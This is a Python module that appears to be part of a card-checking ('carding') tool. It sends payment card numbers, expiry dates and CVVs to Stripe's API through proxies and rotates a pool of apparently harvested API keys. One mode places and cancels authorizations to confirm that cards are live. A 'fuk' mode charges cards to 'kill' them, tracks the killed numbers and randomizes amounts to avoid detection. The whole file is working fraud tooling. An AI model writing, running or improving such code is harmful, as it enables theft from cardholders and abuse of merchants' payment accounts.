import asyncio, random, time
import config as C, keys, http_client
from cards import Card
from storage import Profile

class BadKey(Exception): pass
class Rate(Exception): pass
class Decl(Exception):
    def __init__(s, code, msg, dc=None, otp=None):
        s.code,s.msg,s.dc,s.otp=code,msg,dc,otp

async def _post(path, payload, key):
    r = await http_client.req("POST", f"{C.STRIPE}{path}", data=payload,
                              headers={"Authorization": f"Bearer {key}"}, proxy_first=True)
    b = await r.json()
    if r.status == 401: raise BadKey()
    if r.status == 429: raise Rate()
    return b

def _cancel_bg(pi, key):
    asyncio.create_task(_post(f"/payment_intents/{pi}/cancel", {}, key))

async def _one(key, c: Card, mode, amount, variant):
    b = await _post("/payment_methods", {"type":"card","card[number]":c.pan,
        "card[exp_month]":c.mm,"card[exp_year]":c.yyyy,"card[cvc]":c.cvv}, key)
    if "error" in b:
        e=b["error"]; raise Decl(e.get("code",""),e.get("message",""),e.get("decline_code"))
    p = {"amount":str(amount),"currency":"usd","payment_method":b["id"],
         "payment_method_types[]":"card","confirm":"true",
         "capture_method":"manual" if mode=="chk" else "automatic",
         "return_url":C.RETURN_URL}
    p.update(C.VARIANTS[min(variant, len(C.VARIANTS)-1)])
    b = await _post("/payment_intents", p, key)
    if "error" in b:
        e=b["error"]; pi=e.get("payment_intent") or {}
        raise Decl(e.get("code",""),e.get("message",""),e.get("decline_code"),
                   (((pi.get("next_action") or {}).get("redirect_to_url") or {}).get("url")))
    st = b.get("status")
    if st == "requires_action":
        raise Decl("authentication_required","OTP required",None,
                   (((b.get("next_action") or {}).get("redirect_to_url") or {}).get("url")))
    if st == "requires_capture":
        if mode == "chk": _cancel_bg(b["id"], key)
        return "LIVE", b["id"]
    if st == "succeeded": return ("KILLED" if mode=="fuk" else "LIVE"), b["id"]
    if st == "requires_payment_method": raise Decl("generic_decline","Card declined")
    return "UNKNOWN", b["id"]

async def charge(p: Profile, c: Card, mode, amount, force=False):
    from harvest import ensure
    if c.pan in p.killed and not force:
        p.stats["checked"] += 1; p.stats["already"] += 1
        return {"status":"ALREADY","msg":"Card already killed / blocked",
                "code":"memory","key":"db","ms":0}
    if len(keys.alive()) < 3: await ensure(3)

    t0 = time.perf_counter()
    used, tasks = set(), []
    st = {"res": None, "soft": None}
    tries = C.KILL_TRIES if mode == "fuk" else C.CHK_TRIES
    was = c.pan in p.killed

    async def run(i):
        key = keys.pick(used, tier_min=2 if mode == "fuk" else 1)
        if not key: return
        used.add(key)
        amt = amount if i < 2 else amount + random.randint(0, 99)
        try:
            status, pi = await _one(key, c, mode, amt, i)
            keys.bump(key, False)
            if status == "KILLED": p.remember(c.pan)
            if st["res"] is None:
                st["res"] = {"status":status,"msg":"SUCCESS","key":keys.mask(key)}
            elif mode == "fuk" and status == "KILLED": _cancel_bg(pi, key)
        except Decl as d:
            keys.bump(key, False)
            code = d.dc or d.code
            if d.otp:
                r = {"status":"OTP","msg":C.TXT.get(code,"OTP required"),
                     "code":code,"otp":d.otp,"key":keys.mask(key)}
            elif code in C.BLOCKED_CODES or (was and code not in C.HARD_CODES):
                r = {"status":"ALREADY","msg":C.TXT.get(code,"Already blocked"),
                     "code":code,"key":keys.mask(key)}
            else:
                r = {"status":"DEAD","msg":C.TXT.get(code, d.msg or "Card declined"),
                     "code":code,"key":keys.mask(key)}
            if st["res"] is not None: return
            if mode == "fuk" and r["status"] != "DEAD": st["soft"] = st["soft"] or r
            elif mode == "fuk" and code in C.RISK_CODES: st["soft"] = st["soft"] or r
            else: st["res"] = r
        except BadKey: keys.bump(key)
        except Rate: pass
        except Exception: pass

    for i in range(tries):
        tasks.append(asyncio.create_task(run(i)))
        w = 0.0
        while w < C.HEDGE_MS / 1000 and st["res"] is None:
            await asyncio.sleep(0.01); w += 0.01
        if st["res"]: break
        if len(keys.alive()) <= 1 and i >= 2: break

    end = time.perf_counter() + 16
    while st["res"] is None and time.perf_counter() < end:
        if all(t.done() for t in tasks): break
        await asyncio.sleep(0.01)
    for t in tasks:
        if not t.done(): t.cancel()

    res = st["res"] or st["soft"] or {"status":"ERROR","msg":"No key available","key":"-"}
    res["ms"] = int((time.perf_counter() - t0) * 1000)
    s = p.stats; s["ms"] += res["ms"]; s["n"] += 1
    if res["status"] == "ALREADY": s["already"] += 1
    return res